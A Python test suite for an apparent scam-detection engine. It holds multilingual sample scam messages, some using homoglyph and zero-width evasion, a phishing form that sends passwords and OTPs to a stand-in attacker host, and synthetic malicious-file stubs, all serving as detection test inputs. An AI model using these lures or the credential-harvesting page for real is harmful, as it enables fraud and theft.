"""
SocialProtect v5.0 Detection Engine — Mandatory Tests A-F, Module Unit Tests,
and Labelled Multi-Language Evaluation Suite.

Run in its own Python process:
  python -m unittest backend/test_detection_eval.py -v
"""

import io
import json
import os
import statistics
import sys
import tempfile
import time
import unittest
import zipfile
from unittest.mock import MagicMock, patch

_tmp_db = tempfile.NamedTemporaryFile(suffix=".db", delete=False)
_tmp_db.close()
os.environ["LOCAL_DB_PATH"] = _tmp_db.name
os.environ["GEMINI_API_KEY"] = ""
os.environ["BRIGHTDATA_API_KEY"] = ""
os.environ["BRIGHTDATA_COLLECTOR_ID"] = ""
os.environ["ENABLE_LIVE_INTEL_LOOKUPS"] = "false"
os.environ["SKIP_ACTIVE_URL_FETCH"] = "true"
os.environ["ENABLE_DEMO_FIXTURES"] = "false"
os.environ["RATE_LIMIT_PER_MINUTE"] = "500"
os.environ["SCAN_RATE_LIMIT_PER_MINUTE"] = "500"

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import main_aws  # noqa: E402
from detection.file_apk_analyzer import analyze_file_static  # noqa: E402
from detection.input_normalizer import normalize_input  # noqa: E402
from detection.qr_payment_analyzer import analyze_qr_and_payment_uris  # noqa: E402
from detection.risk_fusion_engine import CANONICAL_VERDICTS  # noqa: E402
from detection.url_html_forensics import inspect_html_static  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402


# Labelled evaluation corpus (scam = 1, benign = 0, ambiguous = None -> INCONCLUSIVE)
# Intentionally avoids hardcoded demo reference fixtures in most entries so real generalization is measured.
EVAL_CORPUS = [
    # --- English Scams (17) ---
    ("en", 1, "We selected you for a simple online task. Like YouTube videos and earn Rs. 4,000 daily. Pay a refundable registration fee of Rs. 999 to activate your slot."),
    ("en", 1, "Your bank account will be suspended tonight. Update your KYC immediately at https://secure-bank-kyc-help.top/login and enter OTP to verify."),
    ("en", 1, "Digital arrest warrant issued by CBI for money laundering. Stay on this video call and transfer fine to a safe account."),
    ("en", 1, "Customs department notice: your parcel is held due to illegal items. Pay clearance fee Rs. 3,500 via UPI immediately to avoid arrest."),
    ("en", 1, "Guaranteed return! Double your money in 48 hours with our VIP crypto trading desk. Zero-risk 10x profit."),
    ("en", 1, "To process your refund please download AnyDesk from the link and share your screen with customer care."),
    ("en", 1, "Please scan this QR code and enter your UPI PIN to receive your Rs. 2,500 cashback refund immediately."),
    ("en", 1, "Congratulations lucky draw winner! You have won a cash prize of Rs. 50,000. Pay processing fee to claim your reward."),
    ("en", 1, "Instant cash loan approved with no verification and no CIBIL! Pay activation charge first to unlock disbursement."),
    ("en", 1, "We recorded your private video and will send it to your contacts on YouTube unless you pay Rs. 15,000 right now."),
    ("en", 1, "Hi mom my phone is broken this is my new number, urgent please transfer Rs. 8,000 to my friend right now."),
    ("en", 1, "Electricity bill overdue! Power will be disconnected tonight. Call our helpline executive or install billupdate.apk now."),
    ("en", 1, "Prepaid task offer: complete 3 hotel review tasks and earn Rs. 3,200 per day. Deposit Rs. 1,000 security deposit first."),
    # Obfuscation / Adversarial Evasion samples (4)
    ("en", 1, "Send your O\u200bT\u200bP and p\u200ba\u200bs\u200bs\u200bw\u200bo\u200br\u200bd immediately or your account will be blocked."),
    ("en", 1, "Share your O T P now and p a y registration fee to activate your task reward."),
    ("en", 1, "Your b\u0430nk \u0430ccount will be suspended today. Share \u043etp immediately."),  # Cyrillic homoglyphs
    ("en", 1, "Scan this payment request to receive refund: upi://pay?pa=refunddesk@okicici&pn=RefundDesk&am=4500&tn=instant+refund+cashback"),
    # --- Hindi Scams (2) ---
    ("hi", 1, "घर बैठे कमाई करें! पंजीकरण शुल्क जमा करें और ओटीपी तुरंत भेजें।"),
    ("hi", 1, "सीबीआई की तरफ से डिजिटल अरेस्ट का नोटिस है, तुरंत भुगतान करें।"),
    # --- Hinglish Scams (2) ---
    ("hinglish", 1, "Bhai ghar baithe paisa double karo, jaldi karo paise pehle bhejo aur qr code scan karke receive karo"),
    ("hinglish", 1, "Aapka account band hojayega turant, abhi apna otp batao aur jaldi karo"),
    # --- Bengali Scams (2) ---
    ("bn", 1, "ঘরে বসে আয় করুন। অগ্রিম ফি দিন এবং ওটিপি পাঠান।"),
    ("bn", 1, "আপনার বিরুদ্ধে ডিজিটাল অ্যারেস্ট পরোয়ানা জারি হয়েছে, এখনই টাকা জমা দিন।"),
    # --- Banglish Scams (1) ---
    ("banglish", 1, "Apnar bank khata bondho hobe, taratari age taka dao ar otp pathao ekhoni"),
    # --- Benign Messages (16) ---
    ("en", 0, "Rs. 1,250.00 has been debited from your A/c XX4321 at Grocery Mart. Available balance is Rs. 18,400.00."),
    ("en", 0, "INR 25,000.00 credited to your account XX8812 via NEFT salary deposit. Available bal: Rs. 62,150.00."),
    ("en", 0, "This guide explains how scammers steal OTPs and passwords. Banks never ask for your OTP, PIN, or CVV over chat."),
    ("en", 0, "Cyber safety tip: never share your OTP, UPI PIN, or card details with unknown callers pretending to be support."),
    ("en", 0, "RBI advises citizens to stay safe from fake investment ads and never click unknown links received via SMS."),
    ("en", 0, "Hey team, our sprint planning meeting is moved to 3pm tomorrow in Conference Room B."),
    ("en", 0, "Hi mom, I reached home safely from the station. Dinner will be ready around 8pm tonight."),
    ("en", 0, "Your order #49281 has been packed and dispatched. Estimated delivery is Thursday between 2pm and 6pm."),
    ("en", 0, "Happy birthday! Wishing you good health and a wonderful year ahead. Let us catch up this weekend."),
    ("en", 0, "I pushed the latest documentation updates to the shared folder for your review before Friday."),
    ("en", 0, "Can you bring milk, bread, and tomatoes on your way back from the office this evening?"),
    ("hi", 0, "नमस्ते भैया, मैं सुरक्षित घर पहुँच गया हूँ। कल सुबह 10 बजे मिलते हैं।"),
    ("hinglish", 0, "Bhai aaj shaam ko chai peene chalte hain, main 6 baje station pe milunga."),
    ("bn", 0, "হ্যালো দিদি, আমি বাড়ি পৌঁছে গেছি। কাল সকালে দেখা হবে।"),
    ("banglish", 0, "Bhai aaj bikal 5 tay park e dekha hobe, ekta boi niye ashbo."),
    ("en", 0, "Warning signs of online fraudsters often include unrealistic promises. Protect yourself from social engineering."),
    # --- Ambiguous Short Inputs (4) -> must return INCONCLUSIVE ---
    ("en", None, "Hi"),
    ("en", None, "ok thanks"),
    ("en", None, "Call me"),
    ("en", None, "Check this"),
]


def _make_synthetic_apk(perms: list[str], signed: bool = False) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        manifest_content = ("android.permission." + " android.permission.".join(perms)).encode("utf-16le")
        zf.writestr("AndroidManifest.xml", manifest_content)
        zf.writestr("classes.dex", b"dex\n035\x00" + b"\x00" * 32)
        if signed:
            zf.writestr("META-INF/CERT.RSA", b"\x30\x82\x01\x00")
    return buf.getvalue()


class SocialProtectDetectionV5Tests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.client = TestClient(main_aws.app)

    @classmethod
    def tearDownClass(cls):
        try:
            os.unlink(_tmp_db.name)
        except OSError:
            pass

    def _scan_text(self, text: str, platform: str = "WhatsApp") -> dict:
        r = self.client.post("/scan", data={"social_text": text, "platform": platform})
        self.assertEqual(r.status_code, 200, r.text)
        data = r.json()
        # Core v5.0 contract checks on EVERY scan
        self.assertIn(data["verdict"], CANONICAL_VERDICTS)
        self.assertNotIn(data["verdict"], ("SAFE", "LOW_RISK", "SCAM", "Authentic"))
        self.assertEqual(data["engine_version"], "5.0.0")
        self.assertIn("analysis_coverage", data)
        self.assertIn("analysis_status", data)
        self.assertIn("limitations", data)
        return data

    # --- Mandatory Regression Tests A-F ---

    def test_A_task_scam_with_refundable_fee(self):
        d = self._scan_text(
            "Earn Rs. 5,000 daily liking YouTube videos. Pay a refundable registration fee of Rs. 999 to activate your account.",
            "Telegram",
        )
        self.assertIn(d["verdict"], ("HIGH_RISK", "MALICIOUS"))
        self.assertGreaterEqual(d["risk_score"], 56)
        self.assertIn("task_job_scam", d["categories"])
        self.assertIn("advance_fee_fraud", d["categories"])

    def test_B_bank_suspension_link_and_credentials(self):
        d = self._scan_text(
            "Urgent: Your bank account will be suspended today. Update KYC at https://my-bank-verify-login.top and enter your OTP and password.",
            "SMS",
        )
        self.assertIn(d["verdict"], ("HIGH_RISK", "MALICIOUS"))
        self.assertGreaterEqual(d["risk_score"], 82)

    def test_C_neutral_bank_notification_not_flagged(self):
        d = self._scan_text(
            "Rs. 1,250.00 has been debited from your A/c XX4321 at Grocery Mart. Available balance is Rs. 18,400.00.",
            "SMS",
        )
        self.assertEqual(d["verdict"], "NO_THREAT_DETECTED")
        self.assertLess(d["risk_score"], 28)
        self.assertTrue(any("does NOT certify" in lim for lim in d["limitations"]))

    def test_D_educational_otp_article_not_false_positive(self):
        d = self._scan_text(
            "This guide explains how scammers steal OTPs. Never share your OTP, PIN, or password with anyone — banks never ask for them.",
            "Other",
        )
        self.assertEqual(d["verdict"], "NO_THREAT_DETECTED")
        self.assertLess(d["risk_score"], 28)

    def test_E_ambiguous_short_input_returns_inconclusive(self):
        for short_txt in ("Hi", "ok thanks", "12345"):
            d = self._scan_text(short_txt, "WhatsApp")
            self.assertEqual(d["verdict"], "INCONCLUSIVE", f"Expected INCONCLUSIVE for {short_txt!r}, got {d['verdict']}")
            self.assertNotEqual(d["verdict"], "SAFE")

    def test_F_unavailable_ai_and_intel_never_returns_safe(self):
        fake_client = MagicMock()
        fake_client.models.generate_content.side_effect = RuntimeError("Simulated Gemini 503 outage")
        with patch.object(main_aws, "client", fake_client):
            d = self._scan_text("Check this message please without clear clues inside.", "WhatsApp")
            self.assertEqual(d["analysis_status"], "partial")
            self.assertFalse(d["ai_available"])
            self.assertNotEqual(d["verdict"], "SAFE")
            self.assertTrue(any("unavailable" in lim.lower() for lim in d["limitations"]))

    # --- Evaluation Corpus Metrics ---

    def test_G_labelled_evaluation_metrics(self):
        tp = fp = tn = fn = 0
        amb_total = amb_inconclusive = 0
        coverages = []
        latencies_ms = []
        per_lang = {}
        failures = []

        for lang, label, text in EVAL_CORPUS:
            t0 = time.perf_counter()
            res = self._scan_text(text)
            latencies_ms.append((time.perf_counter() - t0) * 1000.0)
            coverages.append(res["analysis_coverage"])

            verdict = res["verdict"]
            if label is None:
                amb_total += 1
                if verdict == "INCONCLUSIVE":
                    amb_inconclusive += 1
                else:
                    failures.append((lang, "AMBIGUOUS", verdict, res["risk_score"], text[:55]))
                continue

            pred_pos = verdict in ("MALICIOUS", "HIGH_RISK", "SUSPICIOUS")
            per_lang.setdefault(lang, {"ok": 0, "total": 0})
            per_lang[lang]["total"] += 1

            if label == 1 and pred_pos:
                tp += 1
                per_lang[lang]["ok"] += 1
            elif label == 0 and not pred_pos:
                tn += 1
                per_lang[lang]["ok"] += 1
            elif label == 0 and pred_pos:
                fp += 1
                failures.append((lang, "FP", verdict, res["risk_score"], text[:55]))
            else:
                fn += 1
                failures.append((lang, "FN", verdict, res["risk_score"], text[:55]))

        precision = tp / (tp + fp) if (tp + fp) else 0.0
        recall = tp / (tp + fn) if (tp + fn) else 0.0
        fpr = fp / (fp + tn) if (fp + tn) else 0.0
        fnr = fn / (fn + tp) if (fn + tp) else 0.0
        f1 = (2 * precision * recall / (precision + recall)) if (precision + recall) else 0.0
        avg_lat = statistics.mean(latencies_ms)
        p95_lat = sorted(latencies_ms)[int(0.95 * (len(latencies_ms) - 1))]
        avg_cov = statistics.mean(coverages)

        print("\n=== SocialProtect v5.0 Evaluation Report ===")
        print(f"Binary samples: {tp + fp + tn + fn} | Ambiguous samples: {amb_total} (INCONCLUSIVE: {amb_inconclusive}/{amb_total})")
        print(f"Confusion Matrix -> TP={tp}, FP={fp}, TN={tn}, FN={fn}")
        print(f"Precision={precision:.4f} | Recall={recall:.4f} | F1={f1:.4f} | FPR={fpr:.4f} | FNR={fnr:.4f}")
        print(f"Latency -> mean={avg_lat:.2f}ms | p95={p95_lat:.2f}ms | Avg Coverage={avg_cov:.1f}%")
        print("Per-language accuracy:")
        for lang, st in sorted(per_lang.items()):
            print(f"  {lang:10s}: {st['ok']}/{st['total']} ({100.0 * st['ok'] / st['total']:.1f}%)")
        if failures:
            print("Misclassifications:", failures)

        # Conservative quality gates (realistic assertions over measured runs)
        self.assertGreaterEqual(recall, 0.90, f"Recall too low: {recall:.2f}, failures={failures}")
        self.assertLessEqual(fpr, 0.10, f"FPR too high: {fpr:.2f}, failures={failures}")
        self.assertEqual(amb_inconclusive, amb_total, f"Ambiguous failures={failures}")

    # --- Modular Analyzer Unit Tests ---

    def test_H_normalizer_evasion_detection(self):
        n = normalize_input("Send O\u200bT\u200bP to b\u0430nk via %68%74%74%70%3a%2f%2fevil.top")
        self.assertGreater(n["zero_width_count"], 0)
        self.assertGreater(n["homoglyph_count"], 0)
        self.assertTrue(n["percent_decoded"])
        self.assertIn("http://evil.top", n["normalized"])

    def test_I_qr_upi_uri_analyzer(self):
        res = analyze_qr_and_payment_uris("Pay here upi://pay?pa=refundhelper@ybl&pn=Help&am=5000&tn=cashback+refund")
        self.assertEqual(len(res["upi_uris"]), 1)
        u = res["upi_uris"][0]
        self.assertEqual(u["payee_vpa"], "refundhelper@ybl")
        self.assertEqual(u["severity"], "high")
        self.assertGreaterEqual(len(u["flags"]), 2)

    def test_J_url_html_forensics_static(self):
        html = (
            '<html><body>'
            '<form action="https://attacker-collect.xyz/steal" method="POST">'
            '<input type="password" name="pwd"/>'
            '<input type="text" name="otp" placeholder="Enter OTP"/>'
            '</form><script>eval(atob("YWxlcnQoMSk="))</script></body></html>'
        )
        res = inspect_html_static(html, "https://bank-login-mirror.top/auth")
        self.assertTrue(res["has_password_form"])
        self.assertTrue(res["has_otp_or_card_field"])
        self.assertTrue(any("different external domain" in f for f in res["findings"]))
        self.assertTrue(any("obfuscated JavaScript" in f for f in res["findings"]))

    def test_K_file_and_apk_static_analyzer_and_endpoint(self):
        # Double extension + PE header
        pe = analyze_file_static(b"MZ\x90\x00" + b"\x00" * 32, "invoice.pdf.exe", "application/octet-stream")
        self.assertEqual(pe["detected_magic"], "executable/pe")
        self.assertTrue(any(e["category"] == "file_extension_spoofing" for e in pe["evidence"]))

        # Office macro marker
        doc = analyze_file_static(b"PK\x03\x04...vbaProject.bin...", "statement.docm", "application/octet-stream")
        self.assertTrue(any(h["rule_id"] == "SP-SIG-VBA-MACRO" for h in doc["signature_hits"]))

        # Synthetic Android APK with dangerous banking-trojan permissions + unsigned
        apk_bytes = _make_synthetic_apk(["BIND_ACCESSIBILITY_SERVICE", "READ_SMS", "SYSTEM_ALERT_WINDOW"], signed=False)
        r = self.client.post(
            "/api/v1/scan/file",
            files={"file": ("BankKYC_Update.apk", io.BytesIO(apk_bytes), "application/vnd.android.package-archive")},
            data={"context_note": "Install this APK to complete KYC"},
        )
        self.assertEqual(r.status_code, 200, r.text)
        data = r.json()
        self.assertIn(data["verdict"], ("HIGH_RISK", "MALICIOUS"))
        self.assertEqual(len(data["file_analysis"]["sha256"]), 64)
        perms = {p["permission"] for p in data["file_analysis"]["apk_analysis"]["dangerous_permissions"]}
        self.assertIn("BIND_ACCESSIBILITY_SERVICE", perms)
        self.assertIn("READ_SMS", perms)
        self.assertFalse(data["file_analysis"]["apk_analysis"]["has_v1_signature"])

    def test_L_stix_taxii_and_sigma_endpoints(self):
        # Scan something with a secret message first so we verify private text is NOT exported to STIX
        self._scan_text("Private note: SECRET_USER_CONVERSATION_XYZ987 earnquick99@okaxis", "WhatsApp")

        stix = self.client.get("/api/v1/intel/stix/bundle")
        self.assertEqual(stix.status_code, 200)
        bundle = stix.json()
        self.assertEqual(bundle["type"], "bundle")
        self.assertNotIn("SECRET_USER_CONVERSATION_XYZ987", json.dumps(bundle))
        self.assertTrue(any(o["spec_version"] == "2.1" for o in bundle["objects"]))

        taxii = self.client.get("/api/v1/intel/taxii")
        self.assertEqual(taxii.status_code, 200)
        self.assertEqual(taxii.json()["spec_version"], "2.1")

        with patch.dict(os.environ, {"API_ADMIN_KEY": "sigma-admin-123"}):
            self.assertEqual(self.client.get("/api/v1/ops/sigma-rules").status_code, 401)
            sr = self.client.get("/api/v1/ops/sigma-rules", headers={"Authorization": "Bearer sigma-admin-123"})
            self.assertEqual(sr.status_code, 200)
            self.assertGreaterEqual(sr.json()["count"], 3)

    def test_M_demo_fixtures_isolated_in_production(self):
        # With ENABLE_DEMO_FIXTURES=false, demo_seed_intelligence must NOT populate known_scam_matches
        h = self.client.get("/health").json()
        self.assertFalse(h["demo_fixtures_enabled"])
        th = self.client.get("/api/v1/threats").json()
        self.assertEqual(th["count"], 0)
        r = self.client.post(
            "/scan",
            data={"social_text": "Contact earnquick99@okaxis for details.", "platform": "WhatsApp"},
        )
        self.assertEqual(r.status_code, 200)
        self.assertEqual(r.json()["known_scam_matches"], [])


if __name__ == "__main__":
    unittest.main(verbosity=2)
